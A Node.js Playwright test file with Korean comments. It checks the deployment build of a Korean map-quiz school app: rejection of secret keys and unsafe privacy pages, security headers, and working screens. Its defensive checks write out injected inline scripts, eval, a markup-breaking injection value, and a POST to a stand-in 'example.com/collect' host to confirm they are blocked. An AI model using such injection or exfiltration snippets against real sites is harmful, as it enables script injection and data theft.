#!/usr/bin/env node
// 배포본 점검: tools/make_deploy.py 로 배포본을 만들고, 응답 머리말(_headers)까지 붙여 내보낸 뒤 진짜 브라우저로 봐요.
//   - 만들기: 관리 키·암호화 안 된 주소·저장소 폴더를 거절하는지, 시험·도구·서버 규칙·문서가 배포본에 섞이지 않는지
//   - 머리말: 보안 머리말(CSP)·틀 금지·HSTS·nosniff 가 실제 응답에 붙는지, 온전한 문서(표준 방식)로 열리는지
//   - 막는지: 문서 안 스크립트·누름 처리기·eval·바깥 스크립트·바깥 그림·바깥으로 보내기가 실제로 막히는지
//   - 안 깨지는지: 첫 화면 → 한 판 → 결과 → 내 기록 → 선생님 학급 만들기(학교 찾기) → 순위표 → 세계·읍면동 지도 → 배경음, 보안 머리말에 걸리는 것 0건
//   - 틀: 남의 페이지 틀 안에서는 브라우저가 막고(머리말), 머리말을 못 정하는 곳(GitHub Pages 흉내)에서도 스크립트가 가리는지
//   - 처리방침: 덜 채운 글·스크립트가 든 글을 거절하는지, 채운 글이 privacy.html 로 들어가 로그인 창에 이어지는지, 그 글이 바깥으로 아무것도 부르지 않는지
// 쓰기: node tests/deploy_test.js [사진 폴더]     (다른 서버를 켤 필요 없음. 포트 8145~8148 을 잠깐 씀)
// 배포본을 기존 시험으로 더 깊이 보려면: node tests/serve_dist.js <배포본> 8145 를 켜 두고  MMK_PORT=8145 node tests/play_test.js …
const { chromium } = require("playwright");
const { spawnSync } = require("child_process");
const fs = require("fs"), path = require("path"), os = require("os"), http = require("http");
const serve = require("./serve_dist");
const ROOT = path.join(__dirname, ".."), PORT = +(process.env.MMK_DIST_PORT || 8145);
const OUT = process.argv[2] || fs.mkdtempSync(path.join(os.tmpdir(), "mmk-shots-"));
const bad = [], ok = (c, m, info) => { if (!c) { bad.push(m); console.log("  ✗", m, info === undefined ? "" : JSON.stringify(info).slice(0, 400)); } };

(async () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "mmk-dist-"));
  const build = (name, args) => { const out = path.join(tmp, name), r = spawnSync("python3", [path.join(ROOT, "tools", "make_deploy.py"), "--out", out, ...args], { encoding: "utf8" }); return { out, code: r.status, text: r.stdout + r.stderr }; };
  const jwt = (role) => "eyJhbGciOiJIUzI1NiJ9." + Buffer.from(JSON.stringify({ role })).toString("base64url") + ".sig";

  // ── 1. 거절해야 하는 것 ──
  const S = ["--backend", "supabase", "--supabase-url", "https://abc.supabase.co", "--supabase-key"];
  for (const [why, args] of [["관리 키(sb_secret_)", [...S, "sb_secret_abc"]], ["service_role 키", [...S, jwt("service_role")]], ["모르는 꼴의 키", [...S, "abc"]], ["빈 키", [...S, ""]],
    ["http 주소", ["--backend", "supabase", "--supabase-url", "http://abc.supabase.co", "--supabase-key", "sb_publishable_x"]],
    ["경로가 붙은 주소", ["--backend", "supabase", "--supabase-url", "https://abc.supabase.co/rest/v1", "--supabase-key", "sb_publishable_x"]],
    ["backend 없이 키만", ["--supabase-key", "sb_publishable_x"]]]) {
    const r = build("no", args); ok(r.code !== 0 && !fs.existsSync(r.out), "거절: " + why, r.text.slice(0, 200));
  }
  const inRepo = spawnSync("python3", [path.join(ROOT, "tools", "make_deploy.py"), "--out", path.join(ROOT, "js")], { encoding: "utf8" });
  ok(inRepo.status !== 0 && fs.existsSync(path.join(ROOT, "js", "app.js")), "거절: 저장소의 폴더를 배포본 자리로 주면 지우지 않고 멈춤");
  ok(build("anon", [...S, jwt("anon")]).code === 0, "예전 꼴 공개 키(anon)는 받음");
  const sb = build("sb", [...S, "sb_publishable_abc123"]); ok(sb.code === 0, "공개용 키는 받음", sb.text);
  const sbCfg = fs.readFileSync(path.join(sb.out, "js", "config.js"), "utf8"), sbHd = fs.readFileSync(path.join(sb.out, "_headers"), "utf8");
  ok(/"backend": "supabase"/.test(sbCfg) && sbCfg.includes('"url": "https://abc.supabase.co"') && sbCfg.includes("sb_publishable_abc123"), "서버 설정이 배포본에 들어감");
  ok(/connect-src 'self' https:\/\/abc\.supabase\.co;/.test(sbHd) && fs.readFileSync(path.join(sb.out, "index.html"), "utf8").includes("connect-src 'self' https://abc.supabase.co;"), "자료를 주고받는 곳이 우리 서버 하나로 묶임");

  // ── 1-2. 개인정보 처리방침·선생님 저절로 나가기 옵션 ──
  ok(/"teacherIdleMin": 30/.test(sbCfg) && /"privacyUrl": ""/.test(sbCfg) && /⚠ 개인정보 처리방침이 이어져 있지 않아요/.test(sb.text) && !/선생님 저절로 나가기를 껐어요/.test(sb.text), "서버 배포본: 선생님 저절로 나가기 30분이 기본, 처리방침이 없으면 크게 알림", sb.text.slice(-500));
  const t0 = build("t0", [...S, "sb_publishable_abc123", "--teacher-idle-min", "0", "--privacy-url", "https://school.example/privacy"]), t0Cfg = t0.code === 0 ? fs.readFileSync(path.join(t0.out, "js", "config.js"), "utf8") : "";
  ok(t0.code === 0 && /"teacherIdleMin": 0/.test(t0Cfg) && /"privacyUrl": "https:\/\/school\.example\/privacy"/.test(t0Cfg) && /선생님 저절로 나가기를 껐어요/.test(t0.text) && !/처리방침이 이어져 있지 않아요/.test(t0.text), "옵션: 선생님 저절로 나가기 끔(알림)·처리방침 주소", t0.text.slice(-400));
  const tpl = fs.readFileSync(path.join(ROOT, "server", "privacy_template.html"), "utf8"), filled = tpl.replace(/\{\{[^{}]*\}\}/g, "가나다");
  const pvFile = (name, text) => { const f = path.join(tmp, name); fs.writeFileSync(f, text); return f; };
  ok((tpl.match(/\{\{[^{}]*\}\}/g) || []).length >= 20 && !/<script|\son\w+=/i.test(tpl), "처리방침 틀: 채울 자리가 있고 스크립트가 없음");
  for (const [why, args] of [["덜 채운 처리방침(틀 그대로)", ["--privacy-file", pvFile("raw.html", tpl)]], ["스크립트가 든 처리방침", ["--privacy-file", pvFile("js.html", filled.replace("</main>", "<script>1</script></main>"))]],
    ["누름 처리기가 든 처리방침", ["--privacy-file", pvFile("on.html", filled.replace("<h1>", '<h1 onclick="x()">'))]], ["바깥 그림을 부르는 처리방침", ["--privacy-file", pvFile("img.html", filled.replace("</main>", '<img src="https://example.com/a.png"></main>'))]],
    ["바깥 글꼴을 부르는 처리방침", ["--privacy-file", pvFile("font.html", filled.replace("</style>", '@import url("https://fonts.googleapis.com/css2?family=X");</style>'))]],
    ["<!doctype> 없는 처리방침", ["--privacy-file", pvFile("nodoc.html", filled.replace(/^<!doctype html>/i, ""))]], ["없는 파일", ["--privacy-file", path.join(tmp, "nope.html")]],
    ["http 처리방침 주소", ["--privacy-url", "http://school.example/privacy"]], ["주소 꼴이 아닌 처리방침 주소", ["--privacy-url", 'https://a.b/"><script>']],
    ["처리방침 파일과 주소를 함께", ["--privacy-file", pvFile("ok0.html", filled), "--privacy-url", "https://school.example/privacy"]]]) {
    const r = build("no", args); ok(r.code !== 0 && !fs.existsSync(r.out), "거절: " + why, r.text.slice(0, 200));
  }
  const rawMsg = build("no", ["--privacy-file", pvFile("raw.html", tpl)]).text; ok(/아직 채우지 않은 자리/.test(rawMsg) && /\{\{/.test(rawMsg), "덜 채운 자리가 어디인지 알려 줌", rawMsg.slice(0, 300));
  const pv = build("pv", ["--privacy-file", pvFile("ok.html", filled)]); ok(pv.code === 0, "채운 처리방침은 받음", pv.text);
  const pvHtml = pv.code === 0 ? fs.readFileSync(path.join(pv.out, "privacy.html"), "utf8") : "";
  ok(/"privacyUrl": "privacy.html"/.test(pv.code === 0 ? fs.readFileSync(path.join(pv.out, "js", "config.js"), "utf8") : "") && /Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'/.test(pvHtml) && !/\{\{/.test(pvHtml)
    && /\/privacy\.html\n  Cache-Control: no-cache/.test(fs.readFileSync(path.join(pv.out, "_headers"), "utf8")), "처리방침이 privacy.html 로 들어가고 설정·머리말에 반영됨");

  // ── 2. 서버 없는 배포본 ──
  const m = build("mock", []); ok(m.code === 0, "배포본 만들기", m.text); if (m.code !== 0) { console.log(m.text); process.exit(1); }
  const all = []; (function walk(d) { for (const f of fs.readdirSync(d)) { const q = path.join(d, f); fs.statSync(q).isDirectory() ? walk(q) : all.push(path.relative(m.out, q)); } })(m.out);
  ok(!all.some((f) => /^(server|tests|tools|node_modules)\//.test(f) || /\.(sql|py|sh|map)$/.test(f) || /^(README|DEVNOTES|DESIGN)\.md$/.test(f)), "시험·도구·서버 규칙·문서는 올리지 않음", all.filter((f) => /^(server|tests|tools)\//.test(f)).slice(0, 5));
  ok(all.includes("index.html") && all.includes("_headers") && all.includes("js/app.js") && all.includes("data/korea.js") && all.includes("assets/bgm/explore.mp3") === fs.existsSync(path.join(ROOT, "assets/bgm/explore.mp3")), "올릴 파일이 다 들어감", all.length);
  const cfgVal = fs.readFileSync(path.join(m.out, "js", "config.js"), "utf8").replace(/^\/\/.*$/gm, ""); // 설명 줄은 빼고 값만
  ok(!/sb_secret_|service_role|eyJ/.test(cfgVal) && /"backend": "mock"/.test(cfgVal) && /"anonKey": ""/.test(cfgVal), "설정 파일에 키가 들어가지 않음(서버 없는 배포본)", cfgVal);
  const html = fs.readFileSync(path.join(m.out, "index.html"), "utf8");
  ok(html.startsWith("<!doctype html>\n<html lang=\"ko\">") && html.indexOf("Content-Security-Policy") < html.indexOf("<script"), "온전한 문서 + 첫 스크립트보다 앞선 보안 머리말");

  const s1 = await serve(m.out, PORT), s2 = await serve(m.out, PORT + 1, { headers: false }); // s2 = 머리말을 못 정하는 곳 흉내
  const frameHost = http.createServer((q, r) => { r.writeHead(200, { "content-type": "text/html; charset=utf-8" }); r.end(`<!doctype html><title>남의 페이지</title><iframe id="f" src="http://localhost:${new URL(q.url, "http://x").searchParams.get("p")}/" width="900" height="600"></iframe>`); });
  await new Promise((r) => frameHost.listen(PORT + 2, "127.0.0.1", r));
  const b = await chromium.launch(), errs = [], csp = [];
  const open = async (vw, vh) => {
    const p = await b.newPage({ viewport: { width: vw, height: vh }, deviceScaleFactor: 2 }); await require("./_page")(p);
    p.on("pageerror", (e) => errs.push(e.message)); p.on("console", (x) => x.type() === "error" && errs.push(x.text()));
    await p.exposeFunction("__cspSay", (t) => csp.push(t));
    await p.addInitScript(() => document.addEventListener("securitypolicyviolation", (e) => window.__cspSay(`${e.violatedDirective} ← ${e.blockedURI || "문서 안"}${e.sourceFile ? " @" + e.sourceFile.split("/").pop() + ":" + e.lineNumber : ""}`)));
    return p;
  };
  const p = await open(1280, 800), base = `http://localhost:${PORT}`;
  const res = await p.goto(base + "/"), H = res.headers();
  const pol = H["content-security-policy"] || "";
  ok(/default-src 'none'/.test(pol) && /script-src 'self';/.test(pol) && /frame-ancestors 'none'/.test(pol) && !/script-src[^;]*unsafe/.test(pol), "응답에 보안 머리말(CSP)", pol);
  ok(H["x-content-type-options"] === "nosniff" && H["referrer-policy"] === "no-referrer" && H["x-frame-options"] === "DENY" && /max-age=31536000/.test(H["strict-transport-security"] || "") && H["cross-origin-opener-policy"] === "same-origin" && /camera=\(\)/.test(H["permissions-policy"] || ""), "나머지 보안 머리말", H);
  ok(H["cache-control"] === "no-cache", "첫 쪽은 늘 새것인지 물음", H["cache-control"]);
  ok((await (await fetch(base + "/assets/favicon.png")).headers.get("cache-control")) === "public, max-age=604800" && (await (await fetch(base + "/js/app.js")).headers.get("cache-control")) === "no-cache", "그림은 한 주, 스크립트는 늘 물음");
  ok((await fetch(base + "/_headers")).status === 404 && (await fetch(base + "/.mmk-deploy")).status === 404, "머리말 파일·표식 파일은 내보내지 않음(시험 서버)");
  await p.waitForFunction(() => document.body.dataset.screen === "home" && document.querySelector("#boot").hidden !== false && typeof GAMES !== "undefined", null, { timeout: 20000 }).catch(() => {});
  await p.waitForTimeout(1500);
  ok(await p.evaluate(() => document.compatMode === "CSS1Compat" && document.documentElement.lang === "ko" && document.body.dataset.screen === "home"), "표준 방식 문서로 첫 화면이 열림");
  ok(await p.evaluate(() => ACCOUNT.backend.id) === "mock", "서버 없는 배포본은 시험용 서버 흉내로 열림");
  await p.screenshot({ path: `${OUT}/deploy_home_1280.png` });
  ok(csp.length === 0, "첫 화면에서 보안 머리말에 걸린 것 없음", csp);

  // ── 3. 실제로 막는지 ──
  const tryBad = async (pg) => pg.evaluate(async () => {
    const r = {};
    const s = document.createElement("script"); s.textContent = "window.__inl = 1"; document.head.appendChild(s); r.inline = window.__inl === 1;
    const d = document.createElement("div"); d.innerHTML = '<img src="assets/favicon.png" onload="window.__onl = 1">'; document.body.appendChild(d);
    setTimeout(() => { try { window.__ev = (0, eval)("1 + 1"); } catch { window.__ev = "막힘"; } try { window.__fn = new Function("return 1")(); } catch { window.__fn = "막힘"; } }, 0); // 시험 도구가 바로 부르면 머리말을 건너뛰어서 타이머 안에서 부름
    setTimeout("window.__st = 1", 0);
    const x = document.createElement("script"); x.src = "https://example.com/x.js"; document.head.appendChild(x);
    new Image().src = "https://example.com/a.png";
    try { await fetch("https://example.com/collect", { method: "POST", body: "x" }); r.send = true; } catch { r.send = false; }
    const f = document.createElement("iframe"); f.src = "https://example.com/"; document.body.appendChild(f);
    await new Promise((z) => setTimeout(z, 700)); r.handler = window.__onl === 1; d.remove(); f.remove();
    r.eval = window.__ev !== "막힘"; r.fn = window.__fn !== "막힘"; r.timer = window.__st === 1;
    return r;
  });
  const n0 = csp.length, blocked = await tryBad(p), seen = csp.slice(n0).join(" | ");
  ok(!blocked.inline && !blocked.handler && !blocked.eval && !blocked.fn && !blocked.timer && !blocked.send, "문서 안 스크립트·처리기·eval·글로 넘긴 타이머·바깥으로 보내기가 막힘", blocked);
  ok(/script-src/.test(seen) && /img-src/.test(seen) && /connect-src/.test(seen) && /frame-src|default-src/.test(seen), "막은 것이 기록에 남음", seen);
  csp.length = 0; errs.length = 0; // 일부러 낸 것 지움

  // ── 4. 안 깨지는지(보안 머리말 아래에서 진짜 화면) ──
  const playOne = async (pg, hash) => {
    await pg.goto("about:blank"); await pg.goto(base + "/index.html" + hash); await pg.waitForTimeout(2200); await pg.click("#goBtn"); await pg.waitForTimeout(600);
    for (let i = 0; i < 40; i++) {
      const st = await pg.evaluate(() => { if (!G.on) return "end"; if (busy) return "busy"; const q = cur(); const gi = q.groups.findIndex((g, i) => !found.has(i)); return [q.groups[gi][0]]; });
      if (st === "end") break; if (st === "busy") { await pg.waitForTimeout(300); continue; }
      const pt = await pg.evaluate(([c]) => { const e = unitBy[c].el, r = e.getBoundingClientRect(); for (let i = 0; i < 400; i++) { const x = r.left + Math.random() * r.width, y = r.top + Math.random() * r.height; if (document.elementFromPoint(x, y) === e) return [x, y]; } return null; }, st);
      if (pt) await pg.mouse.click(pt[0], pt[1]); else await pg.click("#skipBtn"); await pg.waitForTimeout(700);
    }
    await pg.waitForTimeout(1800);
  };
  await playOne(p, "#find?atlas=korea&lv=1");
  ok(await p.evaluate(() => !document.querySelector("#result").hidden && /경험치/.test(document.querySelector("#rXp").textContent)), "한 판을 끝내면 결과와 경험치");
  await p.screenshot({ path: `${OUT}/deploy_result_1280.png` });
  await p.click("#homeBtn"); await p.waitForTimeout(600);
  await p.click("#meBtn"); await p.waitForTimeout(500); ok(await p.evaluate(() => [...document.querySelectorAll("#meBox img")].every((i) => i.complete && i.naturalWidth > 0)), "내 기록 창의 배지 그림");
  await p.click("#acctBtn"); await p.waitForTimeout(400); await p.click('#acctBody [data-v="teacher"]'); await p.waitForTimeout(700);
  await p.fill("#schMount input", "서울교동"); await p.waitForTimeout(1500);
  ok((await p.$$eval("#schMount .sch-list button", (a) => a.length)) >= 1, "학교 찾기(늦게 불러오는 학교 목록)");
  await p.click("#schMount .sch-list button"); await p.fill("#cGrade", "5"); await p.fill("#cName", "3"); await p.fill("#cSize", "3"); await p.click("#clsForm .go"); await p.waitForTimeout(1000);
  ok((await p.$$eval(".pin-card", (a) => a.length)) === 3, "학급 만들기와 비밀번호 카드");
  await p.evaluate(() => document.querySelectorAll("dialog[open]").forEach((d) => d.close()));
  await p.click("#boardBtn"); await p.waitForTimeout(1200); ok(await p.evaluate(() => document.querySelector("#boardBox").open && document.querySelector("#boardBox").textContent.length > 80), "순위표 창");
  await p.screenshot({ path: `${OUT}/deploy_board_1280.png` });
  await p.evaluate(() => document.querySelectorAll("dialog[open]").forEach((d) => d.close()));
  for (const h of ["#find?atlas=world&lv=1", "#find?atlas=dong11&lv=2", "#quiz?theme=hist", "#photo", "#shape?atlas=korea&lv=1", "#flag?atlas=world&lv=2", "#choro?atlas=korea", "#spot?atlas=korea", "#daily"]) {
    await p.goto("about:blank"); await p.goto(base + "/index.html" + h); await p.waitForTimeout(2300);
    const go = await p.$("#goBtn"); if (go && (await go.isVisible())) { await go.click(); await p.waitForTimeout(1200); }
    ok(await p.evaluate(() => !!document.body.dataset.screen && !document.querySelector("#boot:not([hidden])")), "열림: " + h, await p.evaluate(() => document.body.dataset.screen));
  }
  await p.goto(base + "/"); await p.waitForTimeout(1800); await p.click("#soundBtn").catch(() => {}); await p.waitForTimeout(900);
  const snd = await p.evaluate(() => ({ boxes: document.querySelectorAll("dialog[open], .sound-pop:not([hidden])").length, playing: typeof BGM !== "undefined" ? BGM.playing : null })); console.log("소리:", JSON.stringify(snd));
  // 좁은 화면(표준 방식에서 모양이 틀어지지 않는지 사진으로)
  const ph = await open(390, 844); await ph.goto(base + "/"); await ph.waitForTimeout(2500); await ph.screenshot({ path: `${OUT}/deploy_home_390.png` });
  ok(await ph.evaluate(() => document.documentElement.scrollWidth <= innerWidth + 1), "좁은 화면에서 옆으로 넘치지 않음", await ph.evaluate(() => [document.documentElement.scrollWidth, innerWidth]));
  await ph.close();
  ok(csp.length === 0, "화면을 도는 동안 보안 머리말에 걸린 것 없음", csp); ok(errs.length === 0, "화면을 도는 동안 오류 없음", errs);
  csp.length = 0; errs.length = 0;

  // ── 5. 틀(iframe) ──
  const fr = async (port) => { const q = await open(1000, 700); await q.goto(`http://127.0.0.1:${PORT + 2}/?p=${port}`); await q.waitForTimeout(2500); const f = q.frames().find((x) => x !== q.mainFrame()); let r; try { r = await f.evaluate(() => ({ url: location.href, app: !!document.querySelector("#boot, .hub, #map"), text: (document.body.innerText || "").trim().slice(0, 60), games: typeof GAMES !== "undefined", kids: document.body.children.length })); } catch (e) { r = { err: String(e).slice(0, 80) }; } await q.close(); return r; };
  const f1 = await fr(PORT); ok(!f1.app && !f1.games, "머리말이 있으면 남의 페이지 틀 안에서는 브라우저가 열지 않음", f1);
  const f2 = await fr(PORT + 1); ok(!f2.app && !f2.games && f2.kids === 1 && /새 창에서 열어요/.test(f2.text || ""), "머리말을 못 정하는 곳에서도 틀 안에서는 앱을 읽지 않고 새 창 안내만", f2);
  csp.length = 0; errs.length = 0;
  // 머리말 없는 곳(<meta> 만): 그대로 열면 잘 열리고, 막는 것도 같음
  const g = await open(1280, 800); const r2 = await g.goto(`http://localhost:${PORT + 1}/`); await g.waitForTimeout(3000);
  ok(!r2.headers()["content-security-policy"] && await g.evaluate(() => document.body.dataset.screen === "home"), "머리말 없는 곳에서도 첫 화면이 열림");
  ok(csp.length === 0 && errs.length === 0, "머리말 없는 곳: 걸린 것·오류 없음", [csp, errs]);
  const b2 = await tryBad(g); ok(!b2.inline && !b2.handler && !b2.eval && !b2.fn && !b2.timer && !b2.send, "머리말 없는 곳: <meta> 만으로도 스크립트 끼워 넣기·바깥으로 보내기가 막힘", b2);

  // ── 6. 처리방침이 든 배포본: 로그인 창에서 이어지고, 그 글은 바깥으로 아무것도 부르지 않음 ──
  csp.length = 0; errs.length = 0;
  const s3 = await serve(pv.out, PORT + 3), v = await open(1280, 800), base3 = `http://localhost:${PORT + 3}`;
  await v.goto(base3 + "/"); await v.waitForTimeout(2500); await v.click("#meBtn"); await v.waitForTimeout(500);
  ok(await v.evaluate(() => { const a = document.querySelector("#meBody .pv-link"); return !!a && a.getAttribute("href") === "privacy.html" && a.target === "_blank" && a.rel === "noopener noreferrer"; }), "'내 기록' 창에 처리방침으로 가는 글자");
  await v.click("#acctBtn"); await v.waitForTimeout(500);
  const link = await v.$("#acctBody .pv-link"); ok(!!link, "학생 로그인 칸에 처리방침으로 가는 글자"); await v.screenshot({ path: `${OUT}/deploy_login_privacy_1280.png` });
  const [doc] = await Promise.all([v.context().waitForEvent("page"), link.click()]); const outside = [];
  doc.on("request", (r) => { if (!r.url().startsWith(base3)) outside.push(r.url()); }); doc.on("pageerror", (e) => errs.push("privacy: " + e.message)); doc.on("console", (x) => x.type() === "error" && errs.push("privacy: " + x.text()));
  await doc.waitForLoadState("load"); const r3 = await doc.reload(); await doc.waitForTimeout(600);
  ok(doc.url() === base3 + "/privacy.html" && r3.headers()["cache-control"] === "no-cache" && /frame-ancestors 'none'/.test(r3.headers()["content-security-policy"] || "") && r3.headers()["x-content-type-options"] === "nosniff", "처리방침 글에도 응답 머리말이 붙음", [doc.url(), r3.headers()["cache-control"]]);
  const pvSeen = await doc.evaluate(() => ({ h1: document.querySelector("h1").textContent, opener: window.opener === null, mode: document.compatMode, w: document.documentElement.scrollWidth <= innerWidth + 1, tables: document.querySelectorAll("table").length, scripts: document.scripts.length, font: getComputedStyle(document.body).fontSize }));
  ok(pvSeen.h1 === "개인정보 처리방침" && pvSeen.opener && pvSeen.mode === "CSS1Compat" && pvSeen.w && pvSeen.tables >= 5 && pvSeen.scripts === 0 && pvSeen.font === "16px", "처리방침 글이 새 창에서 열림(연 창과 끊김·스크립트 없음·모양 적용)", pvSeen);
  ok(outside.length === 0, "처리방침 글은 바깥으로 아무것도 부르지 않음", outside); await doc.screenshot({ path: `${OUT}/deploy_privacy_1280.png` });
  await doc.setViewportSize({ width: 390, height: 844 }); await doc.waitForTimeout(300);
  ok(await doc.evaluate(() => document.documentElement.scrollWidth <= innerWidth + 1), "처리방침 글: 좁은 화면에서 옆으로 넘치지 않음(표는 표 안에서만 밀림)", await doc.evaluate(() => [document.documentElement.scrollWidth, innerWidth])); await doc.screenshot({ path: `${OUT}/deploy_privacy_390.png` });
  ok(csp.length === 0 && errs.length === 0, "처리방침이 든 배포본: 걸린 것·오류 없음", [csp, errs]);
  await s3.close();

  await b.close(); await s1.close(); await s2.close(); await new Promise((r) => frameHost.close(r)); fs.rmSync(tmp, { recursive: true, force: true });
  console.log("사진:", OUT);
  console.log(bad.length ? "어긋남 " + bad.length + "건" : "어긋남: 없음");
  process.exit(bad.length ? 1 : 0);
})().catch((e) => { console.error("시험이 멈췄어요:", e); process.exit(2); });
